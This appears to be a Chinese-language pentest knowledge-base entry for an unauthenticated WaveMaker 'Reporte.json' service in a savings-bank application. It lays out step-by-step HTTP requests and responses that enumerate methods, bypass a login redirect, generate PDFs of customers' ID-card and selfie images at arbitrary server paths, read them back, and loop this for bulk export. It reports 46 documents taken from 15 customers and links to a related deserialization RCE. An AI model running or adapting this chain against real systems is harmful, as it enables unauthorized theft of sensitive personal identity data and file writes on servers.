# WaveMaker Reporte.json 未授权：客户 KYC 影像导出 + 任意 pathPdf 写盘

## 0. 前置条件（缺一不可）

- WaveMaker 应用模块 `<APP_CTX>`（本例 `bmvcajaahorro`）暴露 JSON-RPC 服务
  `POST /<APP_CTX>/services/Reporte.json`，该构建 **isSecurityEnabled=false**：
  无 Cookie / Authorization / CSRF，公网 443 直连即 200。
- 服务端存在报表模板目录（实测 `/opt/bmv/bankeo/reportes/*.jasper`，
  如 `caja_ahorro_dni_frente.jasper`），且服务运行用户（如 wildfly uid=998）可读写
  `/opt/bmv/bankeo/legajos/`。
- 数据源：库表 `solicitud_ca` 的 `dnifrente` / `dnidorso` / `selfie` 列为 base64 影像，
  主键类 `solicitudid`（UUID）。**只有该表里存在的 UUID 才有影像**。
- 能回读落盘文件：同机 Undertow 静态 handler 暴露 `/bankeo/legajos/`
  （`127.0.0.1:8090` 或 8443；若 443 反代了同一前缀也可直接公网取回）。

## 1. 定方法与签名

```http
GET /<APP_CTX>/services/Reporte.smd HTTP/1.1
Host: <HOST>
```

WaveMaker 的 `.smd` 匿名常可读，明文列出全部 method 与形参名。
基线对照：若对 `/services/Reporte.json`（两段路径）返回 `302 Location: /<APP_CTX>/login.html`，
说明该构建启用了 Spring Security，改走三段路径绕过
（见 KB `wavemaker-jsonrpc-service-path-depth-bypass-spring-security`）。

## 2. cajaAhorro：任意 cuit + solicitudid → 该客户 Legajo 的服务器绝对路径

```http
POST /<APP_CTX>/services/Reporte.json HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"method":"cajaAhorro","params":["<CUIT>","<SOLICITUD_UUID>",false],"id":1}
```

```http
HTTP/1.1 200
{"result":"/opt/bmv/bankeo/legajos/<CUIT>_<SOLICITUD_UUID>/<CUIT>_Legajo.pdf"}
```

- 第三个形参 `indicaEmp`（布尔）实测传 `false` 即可。
- **无归属校验**：换任意 cuit/UUID 都返回对应路径（目录不存在时按模板重建）。
- 无 Cookie/Token 时首户约 108ms，冷缓存户约 10.5s，超时不等于失败。

## 3. generarPDF：jasper 模板 + 任意 pathPdf → KYC 影像 PDF

```http
POST /<APP_CTX>/services/Reporte.json HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"method":"generarPDF",
 "params":["/opt/bmv/bankeo/reportes/caja_ahorro_dni_frente.jasper",
           "<已存在的可写绝对目录>/zz_gen_<marker>.pdf",
           {"solicitudid":"<SOLICITUD_UUID>"}],
 "id":12}
```

```http
HTTP/1.1 200
{"result":"<pathPdf>"}
```

- `pathJasper`：决定用哪个模板渲染。dnifrente/dnidorso/selfie 各有一份模板，
  命名规律 `<产品>_dni_frente|dorso|selfie.jasper`（实测存在
  `caja_ahorro_dni_frente.jasper`；其余按此规律枚举/目录列举）。
- `pathPdf`：**完全由请求方指定的绝对路径**，目录须已存在且应用用户可写。
  内容由「模板 + solicitud_ca 的 base64 影像」决定，不能完全自控字节，
  因此是「任意路径写 PDF」而非任意内容写。
- 第三个参数 `{"solicitudid": "<UUID>"}` 决定取哪一行影像。
- 相关但不同：把 `pathJasper` 指向攻击者可控的本地序列化文件时，
  会走到 `JRLoader.loadObject(...)` 的反序列化链
  （见 KB `jasperreports-jrloader-arbitrary-path-deser-cc6-rce`）——那是 RCE，
  本条是数据导出 + 任意路径写。

## 4. 回读（闭链）

```http
GET /bankeo/legajos/<DIR>/<FILE>.pdf HTTP/1.1
Host: 127.0.0.1:8090
(无 Cookie)
```

```http
HTTP/1.1 200 OK
Content-Type: application/pdf
Content-Length: 338368
%PDF-1.4 ... /Subtype /Image ... /Width 480 /Height 640
```

判据：
- 文件存在、魔数 `%PDF-`、含 `/Subtype /Image`。
- DNI 正反面内嵌图 480x640；人脸自拍 1080x1920。
- 同尺寸同字节数可与磁盘上既有 `*_DNIF.pdf` 对上，证明影像来自 `solicitud_ca` 的 base64 列。
- 公网 443 若不反代 `/bankeo/`，改用目标机环回 8090（不要据此判死）。

## 5. 批量导出

- `solicitudid` 的两个来源：
  1. `POST /<APP_CTX>/services/runtimeService.json` 读 `solicitud_ca`
     （见 KB `hiberdb-runtimeservice.json-通用-orm-数据接口未授权全表读取-可读证件影像`）；
  2. `/bankeo/legajos/` 目录列举，目录名就是 `<CUIT>_<SOLICITUD_UUID>`
     （见 KB `wildfly-bankeo-legajos-unauth-dirlist-bulk-kyc-download`）。
- 循环：`cajaAhorro` 取路径 → `generarPDF` 落新路径 → 静态 handler GET 取回。
  实测规模：15 个不同客户、46 份影像 PDF、27.99MB
  （DNID/DNIF/Selfie/Legajo/Terminos + 附件）。

## 6. 阴性对照与失败原因

| 现象 | 含义 / 处理 |
|---|---|
| `generarPDF` 返回 200，但文件 912B、无 `/Subtype /Image`（imgobj=0） | UUID 不在 `solicitud_ca`，**不是接口失效**；换真实 UUID 再试 |
| 两段路径 `POST /services/Reporte.json` → 302 login.html | 该构建开了 Spring Security；走三段路径绕过（KB 851） |
| `pathPdf` 写盘报错 / 返回路径但文件不存在 | 目录未创建或应用用户不可写；改用 `/opt/bmv/bankeo/legajos/<dir>/` 下 |
| 静态回读 404/403 | 该前缀未暴露或只在 8090 内部可达；用目标机环回或 8443 |
| cajaAhorro 超时（>10s） | 该户目录需重建，加大 timeout，别当失败 |

## 7. 注意

- KYC 影像属敏感个人信息：最小化取证、不外传、报告里打码。
- 写盘会落真实文件，只用自建带标记目录名（如 `zz_gen_<marker>.pdf`），不要覆盖业务文件。
- 整链只读为主；除 `generarPDF` 落新文件外不修改任何业务数据。